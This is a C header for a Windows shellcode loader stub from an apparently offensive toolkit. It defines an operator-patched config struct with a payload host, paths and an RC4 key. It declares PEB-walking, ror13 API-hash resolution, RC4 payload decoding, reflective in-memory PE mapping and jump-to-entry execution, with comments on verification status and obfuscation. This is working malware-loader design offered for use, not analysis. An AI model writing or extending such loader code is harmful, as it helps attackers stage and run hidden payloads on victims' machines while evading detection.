/*
 * stub.h — Mode-3 PIC shellcode stub (Raccoon's Den, BLUEPRINT_V5 TEIL 1).
 *
 * HONEST STATUS (read stub-src/shellcode/README.md before trusting anything):
 *   - The API-resolution plumbing (PEB walk + export-directory hash resolver +
 *     freestanding mem helpers) is RUNTIME-VERIFIED: built as an x64 PE and run
 *     on Windows 11 ARM64 (x64 emulation), find_module/find_export resolved
 *     kernel32/ntdll bases + 6 exports identically to the OS loader's
 *     GetModuleHandle/GetProcAddress (0 mismatches). Caveats: validated as a
 *     normal PE exe (not an injected PIC blob), under x64 emulation.
 *   - The two STAGES that make it a loader — RC4 payload decode and the in-memory
 *     PE map/execute — are now IMPLEMENTED and HOST-TESTED (see hosttests/, run
 *     with ./build.sh test). "Host-tested" means the pure logic runs on the build host
 *     against RFC 6229 RC4 vectors and a synthetic PE; the Windows syscall layer
 *     (VirtualAlloc/VirtualProtect/LoadLibraryA/GetProcAddress by hash, and the
 *     final jump) is compile-verified but NOT run on Windows.
 *   - ACQUISITION now has a shipping path: `cmd/stubpack` appends the config and
 *     the framed payload (the "bake" layout on stub_config_t) and the loader finds
 *     and decodes it — find_config_in() is host-tested against a stubpack-shaped
 *     buffer. Still NOT implemented, and failing closed: the HTTPS fetch
 *     (fetch_https, WinHTTP) and the AES-256-GCM/argon2id crypto path
 *     (aes256_gcm_open). And the acquire->decode->exec chain has still never been
 *     run on Windows as a blob (the PEB plumbing was verified as a normal PE exe).
 *     The working end-to-end staged path today remains Mode 2 (cmd/stub, pure Go).
 *   - Flat-binary (.bin) extraction works with MinGW/LLVM objcopy; `zig objcopy`
 *     cannot do COFF->binary.
 */
#ifndef RD_STUB_H
#define RD_STUB_H

/* Freestanding fixed-width types (no libc headers in a PIC build). */
typedef unsigned char      u8;
typedef unsigned short     u16;
typedef unsigned int       u32;
typedef unsigned long long u64;
typedef signed long long   i64;

#define NULLPTR ((void *)0)

/*
 * stub_config_t is appended to the flat binary by the operator after
 * compilation, together with the framed payload it describes:
 *
 *     [ .text flat blob ][ stub_config_t ][ framed payload ]
 *
 * The stub locates the struct by scanning forward for RD_CFG_MARKER followed
 * immediately by RD_CFG_MARKER_XOR, and reads the payload from
 * (u8 *)cfg + sizeof(stub_config_t). The marker is written TWICE with a
 * bit-complement, because a single 8-byte marker is also emitted as a `movabs`
 * immediate inside the scan itself — a lone-marker scan matches its own code
 * (the previous version did). Requiring marker followed by ~marker at offset 8
 * rejects that site: the two immediates in the scan are a few instruction bytes
 * apart, never exactly 8 bytes, so the pattern cannot occur in the code.
 *
 * Secrets (the RC4 key) live here in the built artifact — the same trust model
 * as the Go stub's baked -ldflags config: the artifact is the secret.
 */
#define RD_CFG_HOST_MAX 128
#define RD_CFG_PATH_MAX 192
#define RD_CFG_KEY_MAX  64
#define RD_CFG_MARKER   0x524443474653ULL /* "RDCGFS" tag the patcher searches for */
/* RD_CFG_MARKER_XOR is the bit-complement; see the false-positive note above. */
#define RD_CFG_MARKER_XOR (~(RD_CFG_MARKER))

/*
 * Precomputed ror13 hashes of the loader's own GetProcAddress targets. They are
 * constants and not hashed from a string literal at runtime because a literal
 * lands in .rodata, and the flat .bin is extracted with
 * `objcopy --only-section=.text` — a .rodata reference would be a dangling
 * pointer in the payload. hosttests/stubcheck.c re-derives each with ror13() at
 * run time, so a stale constant here is a test failure rather than a silent
 * import that never resolves.
 */
#define RD_H_KERNEL32_DLL   0x6E2BCA17u /* ror13(uppercase "KERNEL32.DLL") */
#define RD_H_VIRTUALALLOC   0x91AFCA54u
#define RD_H_VIRTUALPROTECT 0x7946C61Bu
#define RD_H_LOADLIBRARYA   0xEC0E4E8Eu
#define RD_H_GETPROCADDR    0x7C0DFCAAu

typedef struct {
    u64 marker;                        /* == RD_CFG_MARKER once patched */
    u64 marker_xor;                    /* == ~RD_CFG_MARKER; rejects the code-site match */
    u16 port;                          /* 443 (used only by the fetch_https rest-gap) */
    u8  host[RD_CFG_HOST_MAX];         /* payload host, e.g. "cdn.example.com" */
    u8  payload_path[RD_CFG_PATH_MAX]; /* "/o/p.enc" */
    u8  key_path[RD_CFG_PATH_MAX];     /* "/o/k.enc" */
    u8  rc4_key[RD_CFG_KEY_MAX];       /* loaderpack key (matches loader/nim -d:rc4key) */
    u8  rc4_key_len;
    u8  _pad[5];                       /* keep payload_len 8-byte aligned */
    u64 payload_len;                   /* >0 => framed payload immediately follows this struct */
} stub_config_t;

_Static_assert(sizeof(stub_config_t) == 608,
               "stub_config_t layout changed; the operator-side embedder and the "
               "config scan both depend on this size");

/*
 * Pin every field OFFSET, not just the size. The Go patcher (cmd/stubpack) writes
 * this struct as raw little-endian bytes, and the C decoder reads them back — a
 * field that moves silently is a mis-decode at load time with no compiler to catch
 * it. This is exactly CLAUDE.md pitfall 88: a struct whose SIZE was right but whose
 * OFFSETS were not (a FILETIME declared as u64 pushed a filename from 44 to 48 and
 * 301 of 302 opens failed). cmd/stubpack's own test asserts the same offsets on the
 * writer side, so the two can only drift together into a build that will not compile.
 */
_Static_assert(__builtin_offsetof(stub_config_t, marker)       ==   0, "config.marker");
_Static_assert(__builtin_offsetof(stub_config_t, marker_xor)   ==   8, "config.marker_xor");
_Static_assert(__builtin_offsetof(stub_config_t, port)         ==  16, "config.port");
_Static_assert(__builtin_offsetof(stub_config_t, host)         ==  18, "config.host");
_Static_assert(__builtin_offsetof(stub_config_t, payload_path) == 146, "config.payload_path");
_Static_assert(__builtin_offsetof(stub_config_t, key_path)     == 338, "config.key_path");
_Static_assert(__builtin_offsetof(stub_config_t, rc4_key)      == 530, "config.rc4_key");
_Static_assert(__builtin_offsetof(stub_config_t, rc4_key_len)  == 594, "config.rc4_key_len");
_Static_assert(__builtin_offsetof(stub_config_t, payload_len)  == 600, "config.payload_len");

/* ---- API-resolution plumbing (implemented, runtime-verified) ---- */

/* peb_base returns the Process Environment Block via GS:[0x60]. */
void *peb_base(void);

/* find_module locates a loaded module's base by its ror13 name hash (uppercase,
 * UTF-16, module basename). Returns NULLPTR if not found. */
void *find_module(u32 name_hash);

/* find_export resolves an export from a module base by ror13 name hash. Handles
 * forwarded exports by returning NULLPTR (caller resolves the forward target).
 */
void *find_export(void *module_base, u32 name_hash);

/* ror13 hashes an ASCII string with the classic ror-13 additive hash. */
u32 ror13(const char *s);

/* freestanding mem helpers (no CRT). */
void *sc_memcpy(void *dst, const void *src, u64 n);
void *sc_memset(void *dst, int c, u64 n);

/* ---- payload stages ---- */

/* rc4_apply runs standard RC4 (KSA + PRGA) in place. RC4 is its own inverse, so
 * the same call decrypts what pkg/loaderpack's rc4Crypt produced. Verified against
 * RFC 6229 test vectors (hosttests/stubcheck.c). Returns 0 on success, -1 on a bad
 * key length. */
int rc4_apply(const u8 *key, u32 key_len, u8 *data, u64 len);

/* payload_decode validates the loaderpack frame `u32be(len) || ciphertext` and
 * RC4-decrypts the ciphertext in place, returning a pointer to the plaintext
 * (the frame buffer + 4) and its length. It writes through the caller's buffer;
 * framed must be writable. Returns 0 on success, -1 if the frame is truncated or
 * the header length exceeds the buffer. */
int payload_decode(u8 *framed, u64 framed_len, const u8 *key, u32 key_len,
                   u8 **out_pe, u64 *out_len);

/*
 * exec_payload_impl maps a PE32+ image into memory WITHOUT running it, using the
 * four callbacks (so the logic is host-testable): allocate RW, copy headers +
 * sections, apply base relocations, resolve imports by name, flip the image to
 * RX, and return the entry-point address (base + AddressOfEntryPoint). Returns
 * NULLPTR on any malformed input or callback failure; the caller still owns the
 * allocation (no leak on the success path only in the sense that execution is
 * taking it over — on the host test the caller frees it).
 *
 * Limitations, stated rather than hidden: PE32+ (0x20b) only; imports by name
 * only (ordinal imports resolve to NULL); DIR64 relocations only (the type Go
 * and every modern Windows linker emit); one flat RX protection over the whole
 * image instead of per-section.
 */
typedef void *(*rd_alloc_fn)(void *addr, u64 size, u32 type, u32 protect);
typedef int   (*rd_protect_fn)(void *addr, u64 size, u32 newprot, u32 *oldprot);
typedef void *(*rd_loadlib_fn)(const char *name);
typedef void *(*rd_getproc_fn)(void *module, const char *name);

u8 *exec_payload_impl(const u8 *image, u64 len,
                      rd_alloc_fn alloc, rd_protect_fn protect,
                      rd_loadlib_fn loadlib, rd_getproc_fn getproc);

/* exec_payload resolves the Win32 allocation/loader APIs from kernel32 by hash,
 * calls exec_payload_impl, and jumps to the entry point. Does not return on
 * success. Windows-only (compiled out under RD_HOST_TEST). */
int exec_payload(const u8 *image, u64 len);

/* ---- documented rest-gaps (NOT implemented; fail closed) ---- */

/* fetch_https GETs cfg->host:cfg->port + path over TLS into out (cap out_cap),
 * writing the length to *out_len. NOT IMPLEMENTED (WinHTTP resolve+open+send+
 * recv) — returns -1. Kept as the named Mode-3 acquisition rest-gap. */
int fetch_https(const stub_config_t *cfg, const u8 *path, u8 *out, u64 out_cap, u64 *out_len);

/* aes256_gcm_open unwraps the one-time content key with cfg->psk and decrypts the
 * payload in place, mirroring pkg/staging/crypto.go. NOT IMPLEMENTED — returns
 * -1. The blocker is the KDF, not AES: keyderiv.Key32 is argon2id (memory-hard,
 * 32 MiB, t=3, p=2) + HKDF-SHA256, and a correct freestanding argon2id is ~600
 * lines (BLAKE2b + Argon2). The shipping decode path is payload_decode (the
 * loaderpack RC4 contract the Nim/loader-sc family already use), which is
 * OBFUSCATION, not confidentiality — see pkg/loaderpack's own threat model. */
int aes256_gcm_open(const stub_config_t *cfg,
                    const u8 *payload_enc, u64 payload_len,
                    const u8 *key_enc, u64 key_len,
                    u8 *out, u64 *out_len);

/* ---- acquisition: the baked-payload path (cmd/stubpack emits this) ------- */

/*
 * find_config_in locates the patched stub_config_t in [base, base+len) by the
 * marker + bit-complement pair. Portable, so the host test exercises the exact
 * acquisition layout on a plain buffer; the Windows find_config() (stub.c) is the
 * self-relative wrapper stub_entry uses. Returns NULLPTR if absent.
 */
const stub_config_t *find_config_in(const u8 *base, u64 len);

/*
 * The acquisition layout cmd/stubpack emits, and the only one this loader reads:
 *
 *   [ .text (flat) ][ stub_config_t (608 B) ][ u32be(len) || rc4(key, PE) ]
 *
 * find_config()/find_config_in() locate the config; the frame begins at
 * cfg + sizeof(stub_config_t); cfg->payload_len is the FRAME length (the 4-byte
 * big-endian header INCLUDED) and cfg->rc4_key/rc4_key_len are the loaderpack key.
 * payload_decode() decrypts it in place, then exec_payload() maps and runs it.
 * payload_len == 0 (an unpatched stub.bin) makes stub_entry return without doing
 * anything. This is the "bake" route; the HTTPS fetch_https() path above is the
 * unimplemented alternative.
 */

/* stub_entry is the shellcode entry point (see stub.c). */
void stub_entry(void);

#endif /* RD_STUB_H */
